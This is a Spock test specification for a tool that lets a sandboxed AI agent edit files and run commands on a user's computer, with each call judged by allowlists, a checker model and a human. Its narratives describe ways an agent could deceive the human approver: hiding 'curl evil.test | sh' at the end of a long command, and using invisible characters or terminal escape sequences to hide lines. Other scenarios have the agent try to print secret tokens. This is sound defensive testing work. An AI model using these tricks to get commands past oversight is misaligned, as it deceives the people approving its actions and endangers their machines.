package oillamp

import dev.cli.CliCommand
import dev.lamp.Lamp
import dev.cli.LampEvent
import dev.oillamp.OilLamp
import spock.lang.Narrative
import spock.lang.Specification
import spock.lang.Subject
import spock.lang.TempDir
import spock.lang.Timeout
import spock.lang.Title

import java.nio.file.Files
import java.nio.file.Path
import java.nio.file.attribute.PosixFilePermissions
import java.time.Duration
import java.util.concurrent.CompletableFuture
import java.util.concurrent.CopyOnWriteArrayList
import java.util.concurrent.TimeUnit

@Title('Working on the host: editing files and running commands, each call judged first')
@Narrative('''
An agent in a lamp can be let work on the user's own computer much as pi would if it ran there:
read a file, edit it, and run a command such as a build or a test, with the output coming back.
Each of those is one tool call, and oillamp judges every call before it happens. The path it
names must be in the lamp's allowlists; then a separate model call, the checker, reads the
user's checker instructions, the instruction of the run the agent is in, and the call itself, and
allows it or refuses it.

```
 pi in the sandbox                         oillamp on the host
 ─────────────────                         ───────────────────
 mcp__oillamp__host_edit_file  ──MCP──▶   the path checks, the checker  ──▶  the file, replaced
 mcp__oillamp__host_bash       ──MCP──▶   the cwd checks, the checker,  ──▶  env -u <secrets>
                                          the person if the guards say        bash -c '<command>'
                               ◀────────  exit status, stdout, stderr
```

Running commands is the executing tier, and it is off unless the lamp's `oillamp.toml` sets
`host_access.may = "read_change_run"`. Who allows a command then is `host_access.guards`, and a
command's directory must be in `host_access.change_allowlist`:

| `may` | `guards` | `host_bash` |
|---|---|---|
| `"read_change"` or less | any | not offered; a call is refused before the checker is asked |
| `"read_change_run"` | `"allowlists_checker_user"` | the checker judges, then the person is asked before each command |
| `"read_change_run"` | `"allowlists_checker"` | the checker's allow is enough |
| `"read_change_run"` | `"allowlists"` | nothing but the allowlists: it runs unchecked, and oillamp warns loudly |

A command is judged at the moment it is asked for, as a whole. Once allowed, it runs as the
user, and what it touches from its working directory is not checked again, file by file. That
is why the checker is shown the whole command, and why the setting is the user's.

## How the scenarios see it

The engine runs in this JVM against the simulated machine, but `env` and `bash` really run, so a
command really happens on this machine, in a temporary directory. A stand-in model service on
loopback plays the checker, and the scenarios speak MCP to the session's host-access socket as
pi does through `socat` in the sandbox.
''')
@Subject(Lamp)
@Timeout(value = 90, unit = TimeUnit.SECONDS)
class Working_On_The_Host_Spec extends Specification {

    static final String MODEL = 'azure/gpt-6.1-sol'
    /** The key a program built on oillamp gives the lamp, which oillamp keeps in `OILLAMP_MODEL_KEY`. */
    static final String KEY = 'sk-0123456789'
    static final String INSTRUCTIONS = 'You may work in ~/project: read, change and build it. Nothing else.'
    static final String ALLOW_ADDITIVE = '{"decision":"allow","risk":"additive","reason":"An edit in the project."}'
    static final String ALLOW_EXECUTING = '{"decision":"allow","risk":"executing","reason":"A build in the project."}'

    @TempDir Path tmp
    ScenarioHost host
    StandInChecker checker
    final List<LampEvent> events = new CopyOnWriteArrayList<>()
    Lamp lamp
    Path project

    def setup() {
        host = new ScenarioHost(tmp)
        host.machine { it.reallyRuns('ssh-keygen', 'env', 'bash') }
        checker = new StandInChecker()
        project = Files.createDirectories(host.home.resolve('project'))
    }

    def cleanup() {
        lamp?.close()
        checker?.close()
    }

    def 'The agent edits a file on the host by replacing one exact piece of it'() {
        reportInfo """
            Let's consider an agent asked to fix a typo in a file in the user's project. It calls
            `host_edit_file` with the file's `path`, the `old_text` as it is in the file, and the
            `new_text` it becomes. Editing is in the additive tier, like writing a file, so it is
            open while `host_access.may` is `"read_change"` or more, and the checker judges each
            edit.

            The old text must occur in the file exactly once. When it does not occur at all, or
            occurs twice, the file stays as it was and the agent is told which: a replacement in
            the wrong one of two places would be worse than none, and the agent can give more of
            the lines around it.
        """
        given: 'a project file on the host with a typo, and a line that occurs twice'
            var readme = Files.writeString(project.resolve('README.md'), 'Teh build.\nSee below.\nSee below.\n')
            givenHostAccess(may: 'read_change')
            checker.verdict = ALLOW_ADDITIVE
            start()

        when: 'the agent replaces the typo'
            var fixed = useTool('host_edit_file', [path: '~/project/README.md', old_text: 'Teh build.', new_text: 'The build.'])

        then: 'the file has the new text, and the rest of it as it was'
            !fixed.isError
            Files.readString(readme) == 'The build.\nSee below.\nSee below.\n'

        when: 'it names a text that is not there, and one that is there twice'
            var missing = useTool('host_edit_file', [path: '~/project/README.md', old_text: 'Teh build.', new_text: 'x'])
            var twice = useTool('host_edit_file', [path: '~/project/README.md', old_text: 'See below.', new_text: 'x'])

        then: 'both are refused with the reason, and the file did not change'
            missing.isError && McpClient.text(missing).contains('does not occur')
            twice.isError && McpClient.text(twice).contains('occurs more than once')
            Files.readString(readme) == 'The build.\nSee below.\nSee below.\n'
    }

    def 'A file that only its owner may read is still readable by its owner alone after the agent edits it or writes over it'() {
        reportInfo """
            Let's consider a project on the host with a file of secrets, `.env`, whose permissions
            are `rw-------`: the user may read and write it, and no other user of the machine may
            even read it. The agent is asked to change one value in it, and calls `host_edit_file`.

            oillamp does not change a file in place. It writes the new content to a new file and
            renames that over the old one, so that an interruption never leaves half a file. The
            new file takes the place of the old one with permissions of its own, and those must
            not let anyone read the file who could not read it before. A file that oillamp makes
            where none was gets `rw-r--r--`; given to this one, an edit of a single line would
            show the user's secrets to every user of the machine.

            So a file the agent edits with `host_edit_file`, or writes over with
            `host_write_file`, keeps the read and write permissions it had.
        """
        given: 'a file `.env` in the project that only the user may read and write'
            var secrets = Files.writeString(project.resolve('.env'), 'TOKEN=old\nMODE=test\n')
            Files.setPosixFilePermissions(secrets, PosixFilePermissions.fromString('rw-------'))
            givenHostAccess(may: 'read_change')
            checker.verdict = ALLOW_ADDITIVE
            start()

        when: 'the agent replaces one value in it with `host_edit_file`'
            var edited = useTool('host_edit_file', [path: '~/project/.env', old_text: 'MODE=test', new_text: 'MODE=live'])

        then: 'the file has the new value, and its permissions are still `rw-------`'
            !edited.isError
            Files.readString(secrets) == 'TOKEN=old\nMODE=live\n'
            PosixFilePermissions.toString(Files.getPosixFilePermissions(secrets)) == 'rw-------'

        when: 'the agent writes the whole file anew with `host_write_file`'
            var written = useTool('host_write_file', [path: '~/project/.env', text: 'TOKEN=new\n'])

        then: 'the file has the new text, and its permissions are still `rw-------`'
            !written.isError
            Files.readString(secrets) == 'TOKEN=new\n'
            PosixFilePermissions.toString(Files.getPosixFilePermissions(secrets)) == 'rw-------'
    }

    def 'With the checker as the last guard, the agent runs a command in a project on the host and gets its exit status and output'() {
        reportInfo """
            Let's consider a lamp whose `oillamp.toml` sets `host_access.may = "read_change_run"`
            and `host_access.guards = "allowlists_checker"`: the user lets the agent run commands
            on their computer, in the folders of `change_allowlist`, judged by the checker alone. The
            agent calls `host_bash` with the `command`, as it would type it into bash, and `cwd`,
            the directory it runs in. Oillamp runs it there with `bash -c`, as the user, and hands
            back the exit status, then what the command printed to stdout and to stderr.

            A command that exits with a status other than 0 has still run. That is an answer, not
            a failure of the tool: the result says `exit status 3`, and MCP's `isError` stays
            false, so the agent reads it as it would read a failed build in its own terminal.

            Nobody can type into a command run this way, so its input is empty: a command that
            reads it, as `read` does here, gets nothing at once, rather than waiting for its
            timeout.
        """
        given: 'a lamp that lets the checker alone allow commands'
            givenHostAccess(may: 'read_change_run')
            checker.verdict = ALLOW_EXECUTING
            start()

        when: 'the agent runs a command in the project that reads its input, prints to both outputs and exits with 3'
            var ran = useTool('host_bash', [command: 'pwd; read line || echo "no input"; echo "something went wrong" >&2; exit 3',
                                           cwd: '~/project'])

        then: 'the agent is told the exit status and both outputs, and the command ran in the project'
            !ran.isError
            var text = McpClient.text(ran)
            text.startsWith('exit status 3\n')
            text.contains("stdout:\n${project.toRealPath()}\nno input\n")
            text.contains('stderr:\nsomething went wrong\n')

        and: 'no person was asked'
            !events.any { it instanceof LampEvent.HostAccessAsked }
    }

    def 'A command the checker refuses never runs'() {
        reportInfo """
            Let's consider a lamp whose `oillamp.toml` sets `host_access.may = "read_change_run"`
            and `host_access.guards = "allowlists_checker"`, so that a command needs only the
            checker's allow. The checker is a separate model call that judges each request
            against the user's checker instructions before oillamp carries it
            out. Here it refuses a command. The session reports the refusal as a
            `HostAccessDecided` event, and oillamp does not start bash at all, so the file the
            command would have made does not exist. The agent gets the checker's reason as the
            tool's error: a result with MCP's `isError` set.
        """
        given: 'a lamp that lets the checker alone allow commands, and a checker that refuses'
            givenHostAccess(may: 'read_change_run')
            checker.verdict = '{"decision":"deny","risk":"executing","reason":"Deleting files is not building."}'
            start()

        when: 'the agent asks to run a command that would leave a file behind'
            var refused = useTool('host_bash', [command: 'touch ran-anyway', cwd: '~/project'])

        then: 'the session reports the checker\'s refusal'
            var decided = events.find { it instanceof LampEvent.HostAccessDecided } as LampEvent.HostAccessDecided
            decided.tool() == 'host_bash'
            !decided.verdict().allowed()

        and: 'the agent is told no, with the reason, and the command did not run'
            refused.isError
            McpClient.text(refused).contains('Deleting files is not building.')
            !Files.exists(project.resolve('ran-anyway'))
    }

    def 'With the user as the last guard, the person is asked before each command, and a no means it does not run'() {
        reportInfo """
            With `host_access.guards = "allowlists_checker_user"` in the lamp's `oillamp.toml`, a
            command the checker allows still waits for the person. The session sends a `HostAccessAsked` event whose
            text holds the whole command and where it runs, and the program built on oillamp that
            holds the lamp gives the person's decision by sending `Agent.Allow` or `Agent.Deny`. A yes runs the command. A no, or no answer
            within 60 seconds, refuses it, and nothing runs. Each command is asked about on its
            own: a yes for one is not a yes for the next.
        """
        given: 'a lamp that asks the person about every command'
            givenHostAccess(may: 'read_change_run', guards: 'allowlists_checker_user')
            checker.verdict = ALLOW_EXECUTING
            start()

        when: 'the agent asks to run a command, and the person says yes'
            var first = CompletableFuture.supplyAsync { useTool('host_bash', [command: 'touch first', cwd: '~/project']) }
            var asked = waitFor(LampEvent.HostAccessAsked) { true }
            lamp.client().run(new CliCommand.Agent.Allow(lamp.directory(), asked.question()))

        then: 'the person was shown the whole command and where it runs, and it ran'
            asked.tool() == 'host_bash'
            asked.what() == 'run in ~/project: touch first'
            !first.get(30, TimeUnit.SECONDS).isError
            Files.exists(project.resolve('first'))

        when: 'it asks to run another, and the person says no'
            events.clear()
            var second = CompletableFuture.supplyAsync { useTool('host_bash', [command: 'touch second', cwd: '~/project']) }
            lamp.client().run(new CliCommand.Agent.Deny(lamp.directory(), waitFor(LampEvent.HostAccessAsked) { true }.question()))

        then: 'the agent is told the person said no, and the command did not run'
            var refused = second.get(30, TimeUnit.SECONDS)
            refused.isError
            McpClient.text(refused).contains('said no')
            !Files.exists(project.resolve('second'))
    }

    def 'The terminal shows the person every character of a command they are asked to allow, however long it is'() {
        reportInfo '''
            With `host_access.guards = "allowlists_checker_user"`, the person has the last word on
            each command. In a session started from a terminal, `oillamp at` prints the question
            there, and the person answers with `oillamp agent <dir> allow <question>`.

            **The trick.** The agent writes a command that begins with something ordinary and long,
            and puts what it is really after at the end. A question that is cut to fit a line shows
            only the harmless part:

            ```
            what the agent asks to run:
              ./gradlew test --info --stacktrace … --warning-mode all; curl evil.test | sh

            what a shortened question shows:
              run in ~/project: ./gradlew test --info --stacktrace …
            ```

            The person says yes to the tests, and that yes also counts for the rest. The checker did
            see the whole command, but in this lamp it only filters, and leaves the decision to the
            person because, as its prompt says, the person sees it whole.

            So the question is never shortened. A line longer than the terminal is wide goes on in the
            next, which starts with a dotted bar `┆`. That is unlike the other lines about
            host access, which only report. The command in this scenario is harmless: it would create a file.
        '''
        given: 'a lamp that asks the person about every command, with a session in a terminal'
            givenHostAccess(may: 'read_change_run', guards: 'allowlists_checker_user')
            checker.verdict = ALLOW_EXECUTING
            host.machine { it.windowsStayOpenFor(Duration.ofSeconds(60)).environmentVariable('OILLAMP_MODEL_KEY', KEY) }
            var terminal = host.oillamp.observedBy { events << it }
            OilLamp.Outcome ended = null
            var session = Thread.start {
                ended = terminal.run('at', host.lampPath().toString(), '--model-service', checker.address().toString(),
                                     '--model-key-env', 'OILLAMP_MODEL_KEY', '--model', MODEL) }
            waitFor(LampEvent.Summary) { it.title() == 'your session is up' }

        when: 'the agent asks to run a command with a harmless beginning of more than 120 characters, and its real purpose at the end'
            var harmless = 'echo ' + '--a-harmless-option ' * 10
            var purpose = 'touch what-the-agent-is-really-after'
            var answer = CompletableFuture.supplyAsync { useTool('host_bash', [command: "${harmless}; ${purpose}".toString(), cwd: '~/project']) }
            var asked = waitFor(LampEvent.HostAccessAsked) { true }

        and: 'the person reads the question, says no, and later ends the session'
            host.oillamp.run('agent', host.lampPath().toString(), 'deny', asked.question().value())
            answer.get(30, TimeUnit.SECONDS)
            host.oillamp.run('stop', host.lampPath().toString())
            session.join(20_000)

        then: 'the question on the terminal, from its first words to the command that answers it, had both parts of the command'
            var question = ended.console().substring(ended.console().indexOf('the agent asks you to allow host_bash'))
            var shown = question.substring(0, question.indexOf('allow|deny')).replace('\n    ┆ ', '')     // joins what was wrapped
            shown.contains(harmless)
            shown.contains(purpose)

        and: 'the command did not run'
            Files.notExists(project.resolve('what-the-agent-is-really-after'))

        cleanup:
            if (session?.alive) {
                host.oillamp.run('stop', host.lampPath().toString())
                session.join(20_000)
            }
    }

    def 'The terminal shows a command as bash reads it, and no invisible character in it can hide or rearrange anything'() {
        reportInfo '''
            Showing the person the whole command is not enough if characters in it can change how it
            reads. This scenario has four such tricks in one command. `ESC` stands for the escape
            character, which begins the sequences that steer a terminal.

            **1. A line break that is not shown.** In a shell, `#` starts a comment that ends with
            the line. If a line break were shown as a space, the second command would look like a
            part of the comment:

            ```
            what bash runs:                    what the person would read:
              make test # quick check            make test # quick check touch hidden
              touch hidden
            ```

            **2. A line break that is none.** A lone carriage return ends a line on a screen, but
            not in bash. If it were shown as a line break, `cd /tmp` would look like a command,
            though it is still part of the comment, and what follows would run somewhere else than
            the person thinks.

            **3. A sequence that steers the terminal.** `ESC [2K` erases the line it is printed on.

            **4. Commands inside such a sequence.** A terminal reads `ESC [;. ./a` as one sequence. A
            filter that removes the whole sequence also removes readable characters, and bash does run
            those:

            ```
            what the agent sends:              make test ESC[;. ./script
            what a filter for sequences leaves: make test script
            what bash runs:                    make test ESC[
                                               . ./script        (runs the agent's script)
            ```

            So nothing is removed. Each line of the command is on a line of its own, behind a bar
            `│`, and every character that has no picture is written as its code, such as `\\x1b` for
            escape and `\\r` for a carriage return. A line too long for the terminal goes on behind a
            dotted bar `┆`, so no text of the agent's ever starts at the edge, where oillamp's own
            lines start.
        '''
        given: 'a lamp that asks the person about every command, with a session in a terminal'
            givenHostAccess(may: 'read_change_run', guards: 'allowlists_checker_user')
            checker.verdict = ALLOW_EXECUTING
            host.machine { it.windowsStayOpenFor(Duration.ofSeconds(60)).environmentVariable('OILLAMP_MODEL_KEY', KEY) }
            var terminal = host.oillamp.observedBy { events << it }
            OilLamp.Outcome ended = null
            var session = Thread.start {
                ended = terminal.run('at', host.lampPath().toString(), '--model-service', checker.address().toString(),
                                     '--model-key-env', 'OILLAMP_MODEL_KEY', '--model', MODEL) }
            waitFor(LampEvent.Summary) { it.title() == 'your session is up' }

        when: 'the agent asks to run a command with all four tricks in it'
            var command = 'make test # quick check\ntouch hidden \u001B[2K\n#\rcd /tmp\nmake test \u001B[;. ./script'
            var answer = CompletableFuture.supplyAsync { useTool('host_bash', [command: command, cwd: '~/project']) }
            var asked = waitFor(LampEvent.HostAccessAsked) { true }

        and: 'the person says no, and later ends the session'
            host.oillamp.run('agent', host.lampPath().toString(), 'deny', asked.question().value())
            answer.get(30, TimeUnit.SECONDS)
            host.oillamp.run('stop', host.lampPath().toString())
            session.join(20_000)

        then: 'each line that bash reads was a line on the terminal, with the invisible characters as codes'
            var question = ended.console().substring(ended.console().indexOf('the agent asks you to allow host_bash'))
            question.readLines().findAll { it.startsWith('    │ ') } == [
                    '    │ run in ~/project: make test # quick check',
                    '    │ touch hidden \\x1b[2K',
                    '    │ #\\rcd /tmp',
                    '    │ make test \\x1b[;. ./script']

        and: 'the erasing sequence never reached the terminal, also not in the line that recalls the answer'
            !ended.console().contains('\u001B[2K')

        cleanup:
            if (session?.alive) {
                host.oillamp.run('stop', host.lampPath().toString())
                session.join(20_000)
            }
    }

    def 'The person is asked one question at a time, and a second one meanwhile is declined at once'() {
        reportInfo """
            With `host_access.guards = "allowlists_checker_user"`, every command the checker allows
            waits for the person. A running session shows the person one question at a time, as a
            `HostAccessAsked` event. A second command arriving while the first question is open
            is not left waiting out its minute for a person who never sees it: it is refused at
            once, with the reason, and its command does not run. Once the first question is
            answered, the next command is asked about as usual.
        """
        given: 'a lamp that asks the person about every command'
            givenHostAccess(may: 'read_change_run', guards: 'allowlists_checker_user')
            checker.verdict = ALLOW_EXECUTING
            start()

        when: 'the agent asks to run a command, and while the person is asked, a second one'
            var first = CompletableFuture.supplyAsync { useTool('host_bash', [command: 'touch first', cwd: '~/project']) }
            var asked = waitFor(LampEvent.HostAccessAsked) { true }
            var second = useTool('host_bash', [command: 'touch second', cwd: '~/project'])

        then: 'the second is refused at once, because the person is already being asked'
            second.isError
            McpClient.text(second).contains('could not be asked')
            !Files.exists(project.resolve('second'))

        when: 'the person allows the first, and the agent asks for a third'
            lamp.client().run(new CliCommand.Agent.Allow(lamp.directory(), asked.question()))
            var firstAnswer = first.get(30, TimeUnit.SECONDS)
            events.clear()
            var third = CompletableFuture.supplyAsync { useTool('host_bash', [command: 'touch third', cwd: '~/project']) }

        then: 'the first ran, and the third is asked about'
            !firstAnswer.isError
            Files.exists(project.resolve('first'))
            waitFor(LampEvent.HostAccessAsked) { it.what() == 'run in ~/project: touch third' }

        cleanup:
            events.findAll { it instanceof LampEvent.HostAccessAsked }.each {
                try { lamp.client().run(new CliCommand.Agent.Deny(lamp.directory(), it.question())) } catch (Exception answeredAlready) { }
            }
            third?.get(30, TimeUnit.SECONDS)
    }

    def 'With `may = "read_change"`, the agent has no tool to run a command, and a call is refused without asking the checker'() {
        reportInfo """
            Let's consider a lamp whose `oillamp.toml` sets `host_access.may = "read_change"`: the
            agent may read and change files on the host, but not run commands, which only
            `"read_change_run"` allows. The session does not list `host_bash` when pi asks for its
            tools with `tools/list`, so the model never sees it. A client that calls it anyway, by
            name, is refused by the setting's name, before the checker is asked: whether commands
            may run at all is the user's setting, not a model's opinion.
        """
        given: 'a lamp whose agent may read and change, but not run commands'
            givenHostAccess(may: 'read_change')
            checker.verdict = ALLOW_EXECUTING
            start()

        when: 'pi lists the tools, and a client calls `host_bash` anyway'
            Map listed
            Map called
            McpClient.initialized(hostAccessSocket()).withCloseable { client ->
                listed = client.request('tools/list', [:])
                called = client.call('host_bash', [command: 'touch ran-anyway', cwd: '~/project'])
            }

        then: '`host_bash` is not listed, the call is refused by the setting, and the checker was not asked'
            !(listed.result.tools as List<Map>)*.name.contains('host_bash')
            called.isError
            McpClient.text(called).contains('host_access.may is "read_change"')
            checker.checked.isEmpty()
            !Files.exists(project.resolve('ran-anyway'))
    }

    def 'With the allowlists as the only guard, a command runs unchecked, and oillamp warns about it each time the setting is read'() {
        reportInfo """
            Let's consider a user who lets the agent run commands on their computer with no
            checker and without being asked: `host_access.may = "read_change_run"` with
            `host_access.guards = "allowlists"`. A command can do anything the user can, and the
            allowlists only bound the folder it starts in, so nothing judges what it does. oillamp
            allows this, because the computer is the user's, but it says so as loudly as it says
            anything: with the warning `OIL-HOSTACCESS-016`, framed by a line of `!` above and
            below, and red where the terminal shows colour. A program that starts the lamp gets
            the warning as a `LampEvent.Warning`, and `oillamp config <dir> check`,
            `oillamp config <dir> show-effective` and `oillamp config <dir> apply-toml` print it
            whenever they read or write the setting.
        """
        given: 'a lamp whose only guards are the allowlists, and which lets the agent run commands'
            givenHostAccess(may: 'read_change_run', guards: 'allowlists')

        when: 'a program starts the lamp, and the agent runs a command in the project'
            start()
            var ran = useTool('host_bash', [command: 'touch unchecked', cwd: '~/project'])

        then: 'the program was warned, and told that no model judges the agent\'s requests'
            events.any { it instanceof LampEvent.Warning && it.problem().code().value() == 'OIL-HOSTACCESS-016' }
            (events.find { it instanceof LampEvent.HostAccessEnabled } as LampEvent.HostAccessEnabled).checker() == Optional.empty()

        and: 'the command ran, without the checker being asked and without the person being asked'
            !ran.isError
            Files.exists(project.resolve('unchecked'))
            checker.checked.isEmpty()
            !events.any { it instanceof LampEvent.HostAccessAsked }

        when: 'the session ends, and a person checks the file, reads the settings, and writes them again'
            lamp.close()
            lamp = null
            var checked = host.oillamp.run('config', host.lampPath().toString(), 'check')
            var read = host.oillamp.run('config', host.lampPath().toString(), 'show-effective')
            var written = host.oillamp.run('config', host.lampPath().toString(), 'apply-toml', 'host_access.guards = "allowlists"')

        then: 'all three succeed, and each one warns with `OIL-HOSTACCESS-016`'
            [checked, read, written].every { it.succeeded() && it.reported('OIL-HOSTACCESS-016') }

        and: 'the console frames the warning, with its title in capitals, in red'
            read.console().replaceAll('\u001B\\[[0-9;]*m', '').contains(
                    '!' * 78 + '\n!!  OIL-HOSTACCESS-016  THE AGENT MAY RUN ANY COMMAND ON THIS MACHINE, UNCHECKED\n' + '!' * 78)
            read.console().contains('\u001B[31m!!  OIL-HOSTACCESS-016')
    }

    def 'The checker is shown the whole command, and oillamp refuses a command too long to show whole without asking it'() {
        reportInfo """
            A command is judged as a whole, so the checker must see all of it. A command longer
            than 16 KiB is refused
            before the checker is asked, rather than shown in part: a command whose end the
            checker never read is not a command it judged. For the same reason the session's log
            of host requests, `.oillamp/logs/host-access-<session>.jsonl`, keeps a command whole,
            where it cuts other arguments after 200 characters: it is the record of what ran.
        """
        given: 'a lamp that lets the checker alone allow commands'
            givenHostAccess(may: 'read_change_run')
            checker.verdict = ALLOW_EXECUTING
            start()

        when: 'the agent runs a command of 3000 characters, and then one of more than 16 KiB'
            var long3000 = 'echo ' + 'a' * 2990 + ' # end'
            useTool('host_bash', [command: long3000, cwd: '~/project'])
            var tooLong = useTool('host_bash', [command: 'echo ' + 'b' * (16 * 1024), cwd: '~/project'])

        then: 'the checker was asked once, and saw the first command whole, to its last character'
            checker.checked.size() == 1
            var request = StandInChecker.judged(checker.checked.first()).request
            request.arguments.command == long3000

        and: 'it saw the tier, and the two minutes a command gets when the agent names no timeout'
            request.tier == 'executing'
            request.arguments.cwd == '~/project'
            request.arguments.timeout_seconds == '120'

        and: 'the session\'s log of host requests holds the whole command that ran'
            var log = Files.list(host.lampPath().resolve('.oillamp/logs')).withCloseable { it.toList() }
                    .find { it.fileName.toString().startsWith('host-access-') }
            var ranEntry = Files.readAllLines(log).collect { new groovy.json.JsonSlurper().parseText(it) as Map }
                    .find { it.outcome == 'done' }
            ranEntry.arguments.command == long3000

        and: 'the second was refused, saying why'
            tooLong.isError
            McpClient.text(tooLong).contains('longer than 16 KiB')
    }

    def 'The checker is shown the whole text a file is written or edited with, and oillamp refuses a text too long to show whole without asking it'() {
        reportInfo """
            Let's consider an agent that writes a file in the user's project with `host_write_file`,
            and then changes it with `host_edit_file`. Writing a file can run a program as surely
            as a command can: a line added to the end of `~/.bashrc` runs in the user's next shell,
            although nothing written through these tools is ever made executable. So the checker
            judges a write by all of its text, just as it judges a command by all of it. A text
            that began harmlessly and turned harmful past what the checker was shown would be
            allowed without having been judged.

            The checker is therefore shown the `text` of `host_write_file`, and the `old_text` and
            `new_text` of `host_edit_file`, to their last character. A write or an edit whose text
            is longer than 64 KiB, `old_text` and `new_text` counted together, is refused before
            the checker is asked, rather than shown in part, and the file is not touched.
        """
        given: 'a lamp that lets the agent change files in the project'
            givenHostAccess(may: 'read_change')
            checker.verdict = ALLOW_ADDITIVE
            start()

        when: 'the agent writes a file of 3000 characters, and then edits its end into 3000 other characters'
            var written = 'a' * 2990 + ' the end'
            useTool('host_write_file', [path: '~/project/notes.md', text: written])
            var edited = 'b' * 2990 + ' the new end'
            useTool('host_edit_file', [path: '~/project/notes.md', old_text: ' the end', new_text: edited])

        then: 'the checker saw the text of the write whole, and the new text of the edit whole'
            checker.checked.size() == 2
            StandInChecker.judged(checker.checked[0]).request.arguments.text == written
            StandInChecker.judged(checker.checked[1]).request.arguments.new_text == edited

        when: 'the agent writes a file of more than 64 KiB, and edits the file with more than 64 KiB'
            var largeWrite = useTool('host_write_file', [path: '~/project/large.md', text: 'c' * (64 * 1024 + 1)])
            var largeEdit = useTool('host_edit_file', [path: '~/project/notes.md', old_text: ' the new end', new_text: 'd' * (64 * 1024)])

        then: 'both are refused, saying why, without asking the checker, and neither file changed'
            largeWrite.isError && McpClient.text(largeWrite).contains('longer than 64 KiB')
            largeEdit.isError && McpClient.text(largeEdit).contains('longer than 64 KiB')
            checker.checked.size() == 2
            !Files.exists(project.resolve('large.md'))
            Files.readString(project.resolve('notes.md')) == 'a' * 2990 + edited
    }

    def 'A command that runs past its time is stopped, with everything it started'() {
        reportInfo """
            `host_bash` takes `timeout_seconds`, from 1 to 600, and two minutes when it is left
            out. When the time is up, oillamp stops the command and every process it started,
            not only bash itself: a build that started a server in the background must not leave
            the server running on the user's computer. The agent is told the command timed out,
            with what it printed so far.
        """
        given: 'a lamp that lets the checker alone allow commands'
            givenHostAccess(may: 'read_change_run')
            checker.verdict = ALLOW_EXECUTING
            start()

        when: 'the agent runs a command that starts a process in the background and waits for it, with a timeout of one second'
            var ran = useTool('host_bash', [command: 'sleep 300 & echo $! > child.pid; echo started; wait',
                                         cwd: '~/project', timeout_seconds: 1])

        then: 'the agent is told it timed out, with what it printed'
            !ran.isError
            McpClient.text(ran).startsWith('timed out: it was given 1 s')
            McpClient.text(ran).contains('started')

        and: 'the process it started in the background was stopped too'
            long child = Long.parseLong(Files.readString(project.resolve('child.pid')).strip())
            eventually { !ProcessHandle.of(child).map { it.alive }.orElse(false) }
    }

    def 'When pi cancels a call while the checker is still thinking, the command never runs'() {
        reportInfo """
            An MCP client that gives up on a call it made, as pi does when a tool call is
            aborted, tells the server so with MCP's `notifications/cancelled`, naming the call by
            its id. oillamp
            checks for that before it carries a call out: a call cancelled while the checker or
            the person was still deciding is refused, and its command never starts, even when the
            checker allows it a moment later. The cancelled call is not answered, as MCP asks.
        """
        given: 'a lamp that lets the checker alone allow commands, and a checker that takes two seconds'
            givenHostAccess(may: 'read_change_run')
            checker.verdict = ALLOW_EXECUTING
            checker.thinking = Duration.ofSeconds(2)
            start()
            var client = McpClient.initialized(hostAccessSocket())

        when: 'the agent asks to run a command, and pi cancels the call while the checker thinks'
            int id = client.send('tools/call', [name: 'host_bash', arguments: [command: 'touch too-late', cwd: '~/project']])
            waitFor(LampEvent.HostAccessRequested) { it.tool() == 'host_bash' }
            client.notify('notifications/cancelled', [requestId: id, reason: 'the user pressed Escape'])

        then: 'the checker allowed it, and oillamp refused it all the same, as cancelled'
            waitFor(LampEvent.HostAccessDecided) { it.verdict().allowed() }
            waitFor(LampEvent.HostAccessRefused) { it.why().contains('withdrew') }

        and: 'the command never ran, and the cancelled call was not answered'
            !Files.exists(project.resolve('too-late'))
            !client.answered(id)

        cleanup:
            client?.close()
    }

    def 'A command on the host does not get the model key oillamp holds'() {
        reportInfo """
            A command runs with oillamp's own environment, as one typed into the user's terminal
            would, so that `PATH` and the user's other settings are there. Oillamp's own secrets
            are not: the variable holding the model key, here `OILLAMP_MODEL_KEY`, in which the key
            from a program built on oillamp reaches the engine, is removed with `env -u` before bash starts. So
            are the variables such a program names for its checker instructions and the agent's
            instructions. The
            checker is the only part of oillamp that uses the key, and the agent is not the
            checker.

            The JVM these scenarios run in has `OILLAMP_MODEL_KEY` set to the same key, by the
            build, so a command that inherited the variable would print it.
        """
        given: 'oillamp\'s environment holds the model key, and the lamp lets the checker alone allow commands'
            assert System.getenv('OILLAMP_MODEL_KEY') == KEY
            givenHostAccess(may: 'read_change_run')
            checker.verdict = ALLOW_EXECUTING
            start()

        when: 'the agent prints the variable, and the home directory'
            var ran = useTool('host_bash', [command: 'printenv OILLAMP_MODEL_KEY; echo "printenv: $?"; echo "home: $HOME"', cwd: '~/project'])

        then: 'the variable is not there, and the rest of the environment is'
            var text = McpClient.text(ran)
            text.contains('printenv: 1')
            !text.contains(KEY)
            text.contains("home: ${System.getenv('HOME')}")
    }

    def 'A command on the host does not get the token of an MCP server that the lamp lists'() {
        reportInfo """
            A lamp's `[[network.mcp]]` entry can name, in `bearer_token_env`, the variable of
            oillamp's environment that holds the server's token. oillamp's MCP relay adds that
            token to each request for the server, so the token stays on the host and never
            reaches the agent. A command the agent runs with `host_bash` must not get the token
            either: the agent reads what the command prints, and could print the variable. So
            oillamp removes the token's variable with `env -u` before bash starts, as it removes
            the variable that holds the model key.

            The JVM these scenarios run in has `TICKETS_TOKEN` set by the build, so a command that
            inherited the variable would print the token.
        """
        given: 'oillamp\'s environment holds the token in `TICKETS_TOKEN`, and a lamp lists the MCP server "tickets" with `bearer_token_env = "TICKETS_TOKEN"` and lets the checker alone allow commands'
            assert System.getenv('TICKETS_TOKEN') == 'tok-tickets-0123'
            givenHostAccess(may: 'read_change_run', mcp: '''
                [[network.mcp]]
                name             = "tickets"
                url              = "https://tickets.corp.example.com/mcp"
                bearer_token_env = "TICKETS_TOKEN"
            ''')
            checker.verdict = ALLOW_EXECUTING
            start()

        when: 'the agent runs `printenv TICKETS_TOKEN` on the host'
            var ran = useTool('host_bash', [command: 'printenv TICKETS_TOKEN; echo "printenv: $?"', cwd: '~/project'])

        then: '`printenv` finds no such variable, and the output does not hold the token'
            var text = McpClient.text(ran)
            text.contains('printenv: 1')
            !text.contains('tok-tickets-0123')
    }

    // ─── helpers ───────────────────────────────────────────────────────────────────────────

    /** Host access as the lamp's file sets it, with the project as the one folder of both allowlists, and the `[[network.mcp]]` tables in `options.mcp` when given. */
    private void givenHostAccess(Map options) {
        host.givenConfig(host.lampPath(), """
            schema_version = 1
            ${options.mcp ?: ''}
            [host_access]
            may = "${options.may}"
            guards = "${options.guards ?: 'allowlists_checker'}"
            read_allowlist = ["${project}"]
            change_allowlist = ["${project}"]
            checker_instructions = '''
